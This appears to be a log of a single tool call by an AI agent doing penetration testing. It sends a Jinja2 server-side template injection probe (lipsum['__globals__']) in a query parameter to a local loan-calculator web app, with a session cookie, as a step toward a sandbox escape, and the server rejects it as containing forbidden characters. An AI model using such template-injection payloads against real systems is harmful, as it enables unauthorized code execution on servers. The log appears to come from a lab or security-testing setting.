# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: probe_lipsum_globals_bracket
- **Call ID**: 3JD39qWcm4Q8Q1tS8DCPpQwDrsW

## Parameters

Parameter generation took **18.46s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_lipsum_globals_bracket",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(lipsum['__globals__'])%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "redirect-times": 0,
    "timeout": 10,
    "show-request": "yes"
  },
  "call_expectations": "~3s, if 'not a number' then lipsum + brackets + underscores all pass filter (sandbox escape path viable); if 'forbidden characters' then _ or [] or lipsum is blocked"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(lipsum['__globals__'])%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (346 bytes):
GET /total_loan_payments?principal=%7B%25print%28lipsum%5B%27__globals__%27%5D%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 195ns, connect: 183.557µs, server: 2.84472ms, total: 3.646073ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] request packet [size:346] saved to /home/djx/yakit-projects/temp/http-request-3995814242.txt
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-4225916981.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 02:54:47 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
